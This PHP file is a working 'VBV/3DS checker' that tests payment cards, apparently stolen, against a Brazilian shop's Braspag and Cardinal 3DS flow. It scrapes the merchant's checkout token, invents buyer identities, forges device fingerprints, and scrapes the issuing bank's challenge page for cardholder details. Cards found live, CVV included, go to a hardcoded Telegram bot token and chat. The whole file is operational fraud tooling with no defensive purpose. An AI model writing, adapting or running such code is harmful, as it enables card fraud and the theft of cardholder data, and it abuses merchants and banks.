<?php
// language: php, file: vbv0.php, target: VBv/3DS Braspag/Cardinal + Telegram
header('Content-Type: application/json; charset=utf-8');
error_reporting(0);
set_time_limit(60);

const AMOUNT      = "17445";
const ORG_UNIT_ID = "5b16ebc085282c2b20313e7b";
const UA_PC       = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:154.0) Gecko/20100101 Firefox/154.0";
const UA_MOB      = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Mobile Safari/537.36";

$BOT_TOKEN = "9182236236:AAEBi-j-M1sBA4QIbnOMUrQgf3VIrK7ga-k";
$CHAT_ID   = "-1005656144322";

function uniqid_custom() {
    return sprintf('%x%06d', (int)(microtime(true) * 1000), mt_rand(100000, 999999));
}

function http_req($url, $opts = array()) {
    $ch = curl_init($url);
    $base = array(
        CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => true,
        CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
        CURLOPT_TIMEOUT => 15, CURLOPT_CONNECTTIMEOUT => 8,
    );
    curl_setopt_array($ch, $base + $opts);
    $body = curl_exec($ch);
    $http = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $err  = curl_error($ch);
    curl_close($ch);
    return array($http, is_string($body) ? $body : '', $err);
}

function gerar_pessoa() {
    $headers = array(
        'User-Agent: ' . UA_PC, 'Accept: */*',
        'Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7',
        'Content-Type: application/x-www-form-urlencoded',
        'Origin: https://www.4devs.com.br',
        'Referer: https://www.4devs.com.br/gerador_de_pessoas',
    );
    $data = 'acao=gerar_pessoa&sexo=I&pontuacao=S&idade=0&cep_estado=&txt_qtde=1&cep_cidade=';
    list($h, $b) = http_req('https://www.4devs.com.br/ferramentas_online.php', array(
        CURLOPT_POST => 1, CURLOPT_POSTFIELDS => $data, CURLOPT_HTTPHEADER => $headers,
    ));
    $d = json_decode($b, true);
    if (is_array($d) && isset($d[0]['nome'])) {
        $p = $d[0];
        return array(
            'nome' => $p['nome'], 'cep' => preg_replace('/\D/', '', $p['cep'] ?? '01310100'),
            'estado' => $p['estado'] ?? 'SP', 'bairro' => $p['bairro'] ?? 'Centro',
            'rua' => $p['endereco'] ?? 'Rua Teste', 'cpf' => preg_replace('/\D/', '', $p['cpf'] ?? '12345678909'),
            'cidade' => $p['cidade'] ?? 'São Paulo', 'telefone' => preg_replace('/\D/', '', $p['telefone_fixo'] ?? '11999999999'),
        );
    }
    return array(
        'nome' => 'Cliente Teste ' . mt_rand(1000, 9999), 'cep' => '01310100', 'estado' => 'SP',
        'bairro' => 'Bela Vista', 'rua' => 'Avenida Paulista', 'cpf' => '12345678909',
        'cidade' => 'São Paulo', 'telefone' => '11999999999',
    );
}

function gerar_email($nome) {
    $doms = array('gmail.com','hotmail.com','outlook.com','yahoo.com');
    $clean = strtolower(trim(preg_replace('/[^a-zA-Z0-9]+/', '.', $nome), '.'));
    return $clean . mt_rand(100,999) . '@' . $doms[array_rand($doms)];
}

function pegar_ip() {
    list($h, $b) = http_req('https://api.ipify.org?format=json', array(CURLOPT_HTTPHEADER => array('Accept: application/json')));
    $j = json_decode($b, true);
    return $j['ip'] ?? '127.0.0.1';
}

function pegar_token() {
    $headers = array(
        'User-Agent: ' . UA_MOB, 'Accept: */*', 'Accept-Language: pt-BR,pt;q=0.9',
        'X-Requested-With: XMLHttpRequest', 'Origin: https://www.casavera.com.br', 'Save-Data: on',
    );
    list($h, $b) = http_req('https://www.casavera.com.br/checkout-v3/comp/pagamento/credito/cielo?pgto=1', array(CURLOPT_HTTPHEADER => $headers));
    if (preg_match('/eyJ[A-Za-z0-9_.-]{100,}/', $b, $m)) return $m[0];
    return null;
}

function init_3ds($token, $order_number) {
    $headers = array('Authorization: Bearer ' . $token, 'Content-Type: application/json', 'Origin: https://www.casavera.com.br', 'Referer: https://www.casavera.com.br/');
    $payload = json_encode(array('orderNumber' => $order_number, 'currency' => 'BRL', 'amount' => AMOUNT));
    list($h, $b, $e) = http_req('https://mpi.braspag.com.br/v2/3ds/init', array(CURLOPT_POST => 1, CURLOPT_POSTFIELDS => $payload, CURLOPT_HTTPHEADER => $headers));
    $j = json_decode($b, true);
    return array($b ?: $e, is_array($j) ? $j : array());
}

function cardinal_fp($cc, $reference_id) {
    $fp = md5(uniqid_custom());
    http_req('https://geo.cardinalcommerce.com/DeviceFingerprintWeb/V2/Bin/Enabled', array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => json_encode(array('bin' => substr($cc, 0, 6), 'orgUnitId' => ORG_UNIT_ID)),
        CURLOPT_HTTPHEADER => array('Content-Type: application/json;charset=UTF-8', 'X-Cardinal-Tid: Tid-' . uniqid_custom(), 'Origin: https://www.casavera.com.br', 'Referer: https://www.casavera.com.br/'),
    ));
    $browser = array(
        'Cookies' => array('Legacy' => true, 'LocalStorage' => true, 'SessionStorage' => true), 'DeviceChannel' => 'Browser',
        'Extended' => array(
            'Browser' => array('Adblock' => false, 'AvailableJsFonts' => array('Arial','Courier','Courier New','Georgia','Helvetica','Monaco','Palatino','Tahoma','Times','Times New Roman','Verdana'), 'DoNotTrack' => 'unknown', 'JavaEnabled' => false),
            'Device'  => array('ColorDepth' => 24, 'Cpu' => 'unknown', 'Platform' => 'Linux armv81', 'TouchSupport' => array('MaxTouchPoints' => 5, 'OnTouchStartAvailable' => true, 'TouchEventCreationSuccessful' => true)),
        ),
        'Fingerprint' => $fp, 'FingerprintingTime' => 576, 'FingerprintDetails' => array('Version' => '1.5.1'),
        'Language' => 'pt-BR', 'OrgUnitId' => ORG_UNIT_ID, 'Origin' => 'Songbird', 'Plugins' => array(),
        'ReferenceId' => $reference_id, 'Referrer' => '',
        'Screen' => array('FakedResolution' => false, 'Ratio' => 2.14, 'Resolution' => '883x412', 'UsableResolution' => '833x412', 'CCAScreenSize' => '02'),
        'ThreatMetrixEnabled' => false, 'ThreatMetrixEventType' => 'PAYMENT', 'ThreatMetrixAlias' => 'Default',
        'TimeOffset' => 180, 'UserAgent' => UA_MOB, 'UserAgentDetails' => array('FakedOS' => false, 'FakedBrowser' => false),
        'VcdiClientRequestId' => uniqid_custom(), 'BinSessionId' => uniqid_custom(),
    );
    http_req('https://geo.cardinalcommerce.com/DeviceFingerprintWeb/V2/Browser/SaveBrowserData', array(
        CURLOPT_POST => 1, CURLOPT_POSTFIELDS => json_encode($browser),
        CURLOPT_HTTPHEADER => array('Content-Type: application/json', 'Origin: https://geo.cardinalcommerce.com',
            'Referer: https://geo.cardinalcommerce.com/DeviceFingerprintWeb/V2/Browser/Render?orgUnitId=' . ORG_UNIT_ID . '&referenceId=' . $reference_id . '&origin=Songbird'),
    ));
    return $fp;
}

function enroll_3ds($token, $order_number, $cc, $mes, $ano, $pessoa, $email, $ip, $fp) {
    $payload = array(
        'transactionmode' => 'S', 'merchanturl' => 'https://www.casavera.com.br', 'merchantnewcustomer' => 'false',
        'ordernumber' => $order_number, 'currency' => 'BRL', 'totalamount' => AMOUNT, 'paymentmethod' => 'credit',
        'installments' => '1', 'cardnumber' => $cc, 'cardexpirationmonth' => $mes, 'cardexpirationyear' => $ano,
        'cardalias' => $pessoa['nome'], 'billtocustomerid' => $pessoa['cpf'], 'billtocontactname' => $pessoa['nome'],
        'billtoemail' => $email, 'billtostreet1' => $pessoa['rua'], 'billtostreet2' => $pessoa['bairro'],
        'billtocity' => $pessoa['cidade'], 'billtostate' => $pessoa['estado'], 'billtozipcode' => $pessoa['cep'],
        'billtophonenumber' => $pessoa['telefone'], 'billtocountry' => 'BR', 'shiptosameasbillto' => 'false',
        'deviceipaddress' => $ip, 'device' => array(array('fingerprint' => $fp, 'provider' => 'cardinal')),
        'cart' => array(array('name' => 'Tênis', 'sku' => '863683.37222.199239.51615', 'quantity' => '1', 'unitprice' => AMOUNT)),
        'orderrecurrence' => 'false', 'orderproductcode' => 'PHY', 'useraccountguest' => 'true',
        'useraccountcreateddate' => date('Y-m-d H:i:s'), 'useraccountchangeddate' => date('Y-m-d H:i:s'),
        'useraccountauthenticationmethod' => '02',
    );
    $headers = array('Authorization: Bearer ' . $token, 'Content-Type: application/json', 'Origin: https://www.casavera.com.br', 'Referer: https://www.casavera.com.br/');
    list($h, $b, $e) = http_req('https://mpi.braspag.com.br/v2/3ds/enroll', array(CURLOPT_POST => 1, CURLOPT_POSTFIELDS => json_encode($payload), CURLOPT_HTTPHEADER => $headers));
    return $b ?: $e;
}

function acs_post($acs_url, $pareq) {
    $headers = array('Content-Type: application/x-www-form-urlencoded', 'Origin: https://www.casavera.com.br', 'Referer: https://www.casavera.com.br/', 'User-Agent: ' . UA_MOB);
    list($h, $b) = http_req($acs_url, array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(array('creq' => $pareq, 'threeDSSessionData' => 'MF_' . uniqid_custom())),
        CURLOPT_HTTPHEADER => $headers,
    ));
    return $b;
}

function parse_acs($html) {
    $cred = $contato = $mensagem = '';
    $tipo = 'DESAFIO';
    if (preg_match('/id="CredentialId-0a-desc">([^<]+)</', $html, $m)) $cred = trim($m[1]);
    if (preg_match('/id="CredentialId-1a-desc">([^<]+)</', $html, $m)) $contato = trim($m[1]);
    if (!$contato && preg_match('/[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}/', $html, $m)) $contato = $m[0];
    if (!$cred && preg_match('/\b\d{8,11}\b/', $html, $m)) $cred = $m[0];
    $low = strtolower($html);
    if (strpos($low, 'push') !== false && strpos($low, 'id santander') !== false) $tipo = 'PUSH/ID_SANTANDER';
    elseif (strpos($low, 'push') !== false) $tipo = 'PUSH';
    elseif (strpos($low, 'id santander') !== false) $tipo = 'ID_SANTANDER';
    elseif (strpos($low, 'sms') !== false || strpos($low, 'código') !== false) $tipo = 'SMS/OTP';
    $clean = preg_replace('/<script[^>]*>.*?<\/script>/is', '', $html);
    $clean = preg_replace('/<style[^>]*>.*?<\/style>/is', '', $clean);
    $clean = preg_replace('/<br\s*\/?>|<\/p>|<\/div>/i', "\n", $clean);
    $texto = html_entity_decode(preg_replace('/<[^>]*>/', ' ', $clean));
    $linhas = array_values(array_filter(array_map('trim', explode("\n", preg_replace('/[ \t]+/', ' ', $texto)))));
    foreach ($linhas as $l) {
        $ll = strtolower($l);
        if (strpos($ll, 'para prosseguir') !== false || strpos($ll, 'para concluir') !== false || strpos($ll, 'validar a transação') !== false) { $mensagem = $l; break; }
    }
    if ($mensagem === '') {
        $cands = array_values(array_filter($linhas, fn($l) => strlen($l) > 20 && stripos($l, 'http') === false));
        if ($cands) { usort($cands, fn($a, $b) => strlen($b) - strlen($a)); $mensagem = $cands[0]; }
    }
    return array($cred, $contato, $tipo, $mensagem);
}

function executar_vbv($cc, $mes, $ano, $cvv) {
    $pessoa = gerar_pessoa();
    $email  = gerar_email($pessoa['nome']);
    $ip     = pegar_ip();
    $order_number = (string)time() . mt_rand(100, 999);

    $token = pegar_token();
    if (!$token) return array('status' => 'DECLINED', 'msg' => 'sem_token');

    list($init_raw, $init_json) = init_3ds($token, $order_number);
    $ref_id = $init_json['ReferenceId'] ?? null;
    if (!$ref_id) return array('status' => 'DECLINED', 'msg' => 'init:' . substr($init_raw, 0, 120));

    $fp = cardinal_fp($cc, $ref_id);
    $enroll_raw = enroll_3ds($token, $order_number, $cc, $mes, $ano, $pessoa, $email, $ip, $fp);

    $enroll_json = json_decode($enroll_raw, true);
    if (!is_array($enroll_json)) $enroll_json = array();

    $acs_url = $enroll_json['AcsUrl'] ?? null;
    $pareq   = $enroll_json['Pareq'] ?? null;
    $enr     = strtoupper((string)($enroll_json['VEResEnrolled'] ?? ''));

    if ($acs_url && $pareq) {
        $acs_html = acs_post($acs_url, $pareq);
        list($cred, $contato, $tipo, $msg_banco) = parse_acs($acs_html);
        return array('status' => 'APPROVED', 'cred' => $cred, 'contato' => $contato, 'tipo' => $tipo, 'mensagem' => $msg_banco);
    }

    if (strpos($enroll_raw, 'Customer cannot be authenticated') !== false) {
        return array('status' => 'DECLINED', 'msg' => 'Customer cannot be authenticated');
    }

    if (strpos($enroll_raw, 'AUTHENTICATION_CHECK_NEEDED') !== false || strpos($enroll_raw, 'NOT_ENROLLED') !== false || $enr === 'U') {
        return array('status' => 'DECLINED', 'msg' => 'SEM_DESAFIO_3DS (ENROLL=' . $enr . ')');
    }

    return array('status' => 'DECLINED', 'msg' => substr($enroll_raw, 0, 160));
}

function detectar_bandeira($cc) {
    $n = preg_replace('/\D/', '', $cc);
    if ($n === '') return 'OUTRA';
    if ($n[0] === '4') return 'VISA';
    if (preg_match('/^(5[1-5]|2[2-7])/', $n)) return 'MASTERCARD';
    if (preg_match('/^3[47]/', $n)) return 'AMEX';
    if (preg_match('/^(4011|4312|4389|4514|4576|5041|5066|5067|509|6277|6362|6363|650|6516|6550)/', $n)) return 'ELO';
    if (preg_match('/^(606282|3841)/', $n)) return 'HIPERCARD';
    return 'OUTRA';
}

function detectar_emissor($bin) {
    $b = substr(preg_replace('/\D/', '', $bin), 0, 6);
    $map = array(
        '4011' => 'BANCO ITAU', '4514' => 'BANCO ITAU', '5032' => 'BANCO ITAU',
        '5136' => 'BANCO ITAU', '5208' => 'BANCO ITAU', '5335' => 'BANCO ITAU',
        '4004' => 'SANTANDER', '5473' => 'SANTANDER', '5428' => 'SANTANDER',
        '5164' => 'SANTANDER', '5199' => 'SANTANDER',
        '4006' => 'BRADESCO', '4551' => 'BRADESCO', '5045' => 'BRADESCO',
        '5169' => 'BRADESCO', '5227' => 'BRADESCO',
        '4008' => 'BANCO DO BRASIL', '4552' => 'BANCO DO BRASIL', '5048' => 'BANCO DO BRASIL',
        '5144' => 'BANCO DO BRASIL', '5197' => 'BANCO DO BRASIL',
        '4009' => 'CAIXA', '4553' => 'CAIXA', '5039' => 'CAIXA', '5143' => 'CAIXA',
        '5165' => 'NUBANK', '5166' => 'NUBANK', '5220' => 'NUBANK', '5307' => 'NUBANK',
        '5320' => 'BANCO INTER', '5321' => 'BANCO INTER', '5322' => 'BANCO INTER',
        '5318' => 'C6 BANK', '5319' => 'C6 BANK', '5331' => 'C6 BANK',
        '2233' => 'BANCO ITAU CHILE',
        '5171' => 'MERCADO PAGO', '5231' => 'MERCADO PAGO',
        '5242' => 'PAGSEGURO', '5177' => 'PAGSEGURO',
    );
    if (isset($map[$b])) return $map[$b];
    $p4 = substr($b, 0, 4);
    if (isset($map[$p4])) return $map[$p4];
    return 'BANCO EMISSOR';
}

function detectar_categoria($cc) {
    $n = preg_replace('/\D/', '', $cc);
    $b6 = substr($n, 0, 6);
    $b4 = substr($n, 0, 4);
    $b2 = substr($n, 0, 2);

    $map = array(
        '223306' => 'BLACK', '2233' => 'BLACK',
        '5165'   => 'PLATINUM', '5166' => 'PLATINUM', '5220' => 'PLATINUM',
        '5428'   => 'PLATINUM', '4514' => 'GOLD', '5032' => 'GOLD',
        '4011' => 'GOLD', '4004' => 'GOLD', '4006' => 'GOLD', '4008' => 'GOLD',
        '4009' => 'GOLD', '4551' => 'GOLD', '4552' => 'GOLD', '4553' => 'GOLD',
        '5045' => 'PLATINUM', '5048' => 'PLATINUM', '5039' => 'PLATINUM',
        '5318' => 'PLATINUM', '5319' => 'PLATINUM', '5320' => 'PLATINUM', '5321' => 'PLATINUM',
        '606282' => 'STANDARD', '3841' => 'STANDARD',
    );

    if (isset($map[$b6])) return $map[$b6];
    if (isset($map[$b4])) return $map[$b4];

    if ($b2 === '34' || $b2 === '37') return 'GOLD';
    if (in_array($b2, array('30','36','38','39'))) return 'DINERS';
    if ($b2 === '65') return 'ELO';
    if ($b6 === '606282' || $b4 === '3841') return 'HIPERCARD';

    if (strlen($n) >= 4 && $n[0] === '2') {
        $p4 = (int)$b4;
        if ($p4 >= 2221 && $p4 <= 2720) return 'STANDARD';
    }

    return 'STANDARD';
}

function enviar_telegram_card($cc, $mes, $ano, $cvv, $res, $modo = 'VBV') {
    global $BOT_TOKEN, $CHAT_ID;

    $bin = substr($cc, 0, 6);
    $mascara = $bin . "xxxxxxxxxx" . substr($cc, -4);
    $bandeira = detectar_bandeira($cc);
    $emissor = detectar_emissor($bin);
    $categoria = detectar_categoria($cc);
    $ferramenta = ($modo === 'ZERO') ? 'zero-auth' : 'vbv-3ds';

    $cred = $res['cred'] ?? '';
    $tipo = $res['tipo'] ?? 'DESAFIO';
    $desafio = $res['mensagem'] ?? '';

    $titulo = ($modo === 'ZERO') ? '✅ ZERO AUTH | LIVE REGISTRADA' : '✅ DEAD CHECKER | LIVE REGISTRADA';

    $linhas = array(
        "💳 BIN        : {$bin}",
        "🏦 Emissor    : {$emissor}",
        "📁 Category   : {$categoria}",
        "🛠 Ferramenta : {$ferramenta}",
        "💳 Cartão     : {$mascara}|{$mes}|{$ano}|{$cvv}",
        "🏷 Bandeira   : {$bandeira}",
    );
    if ($modo !== 'ZERO') {
        $linhas[] = "📡 Tipo       : {$tipo}";
        if ($desafio) {
            $desafio_curto = mb_substr($desafio, 0, 140);
            $linhas[] = "📝 Desafio    : {$desafio_curto}";
        }
    }

    $tabela = implode("\n", $linhas);

    $texto  = "<b>{$titulo}</b>\n\n";
    $texto .= "<pre>{$tabela}</pre>\n";

    if ($modo !== 'ZERO' && $desafio) {
        $texto .= "\n<b>Resultado:</b> Desafio {$tipo} enviado ao titular.\n";
    } elseif ($modo === 'ZERO') {
        $texto .= "\n<b>Resultado:</b> Aprovada via Zero Auth.\n";
    }

    $texto .= "\n";
    if ($cred) $texto .= "🔑 <b>Credencial:</b> <code>{$cred}</code>\n";
    $texto .= "👤 <a href=\"https://t.me/TyComiCu7\">@TyComiCu7</a>";

    $ch = curl_init("https://api.telegram.org/bot{$BOT_TOKEN}/sendMessage");
    curl_setopt_array($ch, array(
        CURLOPT_POST => 1,
        CURLOPT_POSTFIELDS => http_build_query(array(
            'chat_id' => $CHAT_ID,
            'text' => $texto,
            'parse_mode' => 'HTML',
            'disable_web_page_preview' => true,
        )),
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_SSL_VERIFYPEER => false,
        CURLOPT_TIMEOUT => 10,
    ));
    curl_exec($ch); curl_close($ch);
}

$input = json_decode(file_get_contents('php://input'), true);
if (is_array($input) && !empty($input['numero'])) {
    $cc  = preg_replace('/\D/', '', $input['numero']);
    $mes = str_pad($input['mes'], 2, '0', STR_PAD_LEFT);
    $ano = $input['ano']; if (strlen($ano) === 2) $ano = '20' . $ano;
    $cvv = preg_replace('/\D/', '', $input['cvv']);
} elseif (!empty($_GET['lista'])) {
    $raw = str_replace(array('%20', ' ', '/'), '|', trim($_GET['lista']));
    $parts = array_values(array_filter(array_map('trim', explode('|', $raw)), fn($v) => $v !== ''));
    if (count($parts) < 4) { echo json_encode(array('success' => false, 'erro' => 'Formato inválido')); exit; }
    $cc = $parts[0]; $mes = str_pad($parts[1], 2, '0', STR_PAD_LEFT);
    $ano = $parts[2]; if (strlen($ano) === 2) $ano = '20' . $ano; $cvv = $parts[3];
} else {
    echo json_encode(array('success' => false, 'erro' => 'Sem dados')); exit;
}

$res = executar_vbv($cc, $mes, $ano, $cvv);

if ($res['status'] === 'APPROVED') {
    enviar_telegram_card($cc, $mes, $ano, $cvv, $res, 'VBV');

    echo json_encode(array(
        'success'  => true,
        'mensagem' => "Live 🛡️ | VBV/3DS (" . ($res['tipo'] ?: 'DESAFIO') . ")",
        'cred'     => $res['cred'],
        'contato'  => $res['contato'],
        'tipo'     => $res['tipo'],
        'desafio'  => $res['mensagem'],
    ));
} else {
    echo json_encode(array('success' => false, 'erro' => 'Die ❌ | ' . ($res['msg'] ?? 'erro')));
}